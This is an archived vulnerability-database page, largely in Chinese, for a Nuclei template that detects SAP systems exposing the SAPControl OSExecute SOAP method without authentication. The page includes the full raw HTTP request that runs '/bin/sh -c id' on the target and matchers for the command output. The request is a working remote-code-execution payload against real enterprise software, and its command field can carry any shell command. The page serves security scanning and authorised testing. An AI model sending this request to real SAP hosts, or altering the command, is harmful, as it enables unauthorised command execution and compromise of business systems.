---
title: 'sap-osexecute-rce: SAPControl OSExecute - Remote Code Execution (RCE)'
cve: ''
severity: 高危
type: ''
vendor: sap
product: sap
published: '2026-02-24'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/sap/sap-osexecute-rce.yaml
biupoc_url: https://poc.biu.life/ti/8uLv0wGD1i28v4g8lBnsnSVkaUTL5AWKBM3oh7ktQa9NzfarJ59QJcua8O-c_Xx14pAH8EdIafbfJZXAvlR1idOKW0rcI4dlv1NsquCK689KYw0
references:
- https://pentest-tools.com/vulnerabilities-exploits/sapcontrol-osexecute-remote-code-execution-rce_28819
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v10.3.9
- https://www.exploit-db.com/exploits/18032
- https://github.com/projectdiscovery/nuclei-templates/blob/main/TEMPLATES-STATS.json
- https://github.com/rapid7/metasploit-framework/blob/master/modules/auxiliary/admin/sap/sap_mgmt_con_osexec.rb
- https://www.rapid7.com/db/modules/exploit/multi/sap/sap_mgmt_con_osexec_payload/
- https://cve.imfht.com/poc_detail/4b8921c5694a092408b01abec678d54e02820688
- https://hacktricks.wiki/en/network-services-pentesting/pentesting-sap.html
---

# sap-osexecute-rce: SAPControl OSExecute - Remote Code Execution (RCE)

> 数据来源：[BiuPoC](https://poc.biu.life/ti/8uLv0wGD1i28v4g8lBnsnSVkaUTL5AWKBM3oh7ktQa9NzfarJ59QJcua8O-c_Xx14pAH8EdIafbfJZXAvlR1idOKW0rcI4dlv1NsquCK689KYw0) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：sap
- **收录日期**：2026-02-24
- **PoC 状态**：Public

## 描述

Detected SAP systems where the SAP Start Service (sapstartsrv) SAPControl SOAP interface exposes the OSExecute web method without authentication.

## PoC

```yaml
id: sap-osexecute-rce

info:
  name: SAPControl OSExecute - Remote Code Execution (RCE)
  author: LRVT,l4rm4nd
  severity: critical
  description: |
    Detected SAP systems where the SAP Start Service (sapstartsrv) SAPControl SOAP interface exposes the OSExecute web method without authentication.
  reference:
    - https://sapdotbasis.wordpress.com/2019/08/08/sapcontrol-command/
    - https://itsiti.com/csmon/
    - https://help.sap.com/docs/SUPPORT_CONTENT/si/3362959700.html
    - https://docs.avantra.com/api/latest/js/sap-control.html
    - https://www.slideshare.net/slideshow/sap-insecurity-scrubbing-sap-clean-with-soap/9951290
  metadata:
    max-request: 1
  tags: misconfig,sap,sapcontrol,soap,rce,osexecute

http:
  - raw:
      - |
        POST / HTTP/1.1
        Host: {{Hostname}}
        Content-Type: text/xml; charset=UTF-8
        SOAPAction: '""'

        <?xml version="1.0" encoding="utf-8"?>
        <SOAP-ENV:Envelope xmlns:SOAP-ENV="http://schemas.xmlsoap.org/soap/envelope/">
          <SOAP-ENV:Header>
            <sapsess:Session xmlns:sapsess="http://www.sap.com/webas/630/soap/features/session/">
              <enableSession>true</enableSession>
            </sapsess:Session>
          </SOAP-ENV:Header>
          <SOAP-ENV:Body>
            <ns1:OSExecute xmlns:ns1="urn:SAPControl">
              <command>/bin/sh -c id</command>
              <async>0</async>
            </ns1:OSExecute>
          </SOAP-ENV:Body>
        </SOAP-ENV:Envelope>

    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - "OSExecuteResponse"
          - "<output>"
        condition: and

      - type: regex
        part: body
        regex:
          - "uid=[0-9]+\\("

      - type: status
        status:
          - 200
# digest: 4b0a00483046022100fdd55365de147610fb1f5bf7533cb30db2503c8249acddd78252a3a408ce8463022100d74d198c04760c503a757f43315763b9dbb01247b35e93f65a429e68194e0ab4:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2026/2026_sap-osexecute-rce-sapcontrol-osexecute-remote-code-execution-rce.yaml`](../../pocs/2026/2026_sap-osexecute-rce-sapcontrol-osexecute-remote-code-execution-rce.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/sap/sap-osexecute-rce.yaml
- https://pentest-tools.com/vulnerabilities-exploits/sapcontrol-osexecute-remote-code-execution-rce_28819
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v10.3.9
- https://www.exploit-db.com/exploits/18032
- https://github.com/projectdiscovery/nuclei-templates/blob/main/TEMPLATES-STATS.json
- https://github.com/rapid7/metasploit-framework/blob/master/modules/auxiliary/admin/sap/sap_mgmt_con_osexec.rb
- https://www.rapid7.com/db/modules/exploit/multi/sap/sap_mgmt_con_osexec_payload/
- https://cve.imfht.com/poc_detail/4b8921c5694a092408b01abec678d54e02820688
- https://hacktricks.wiki/en/network-services-pentesting/pentesting-sap.html
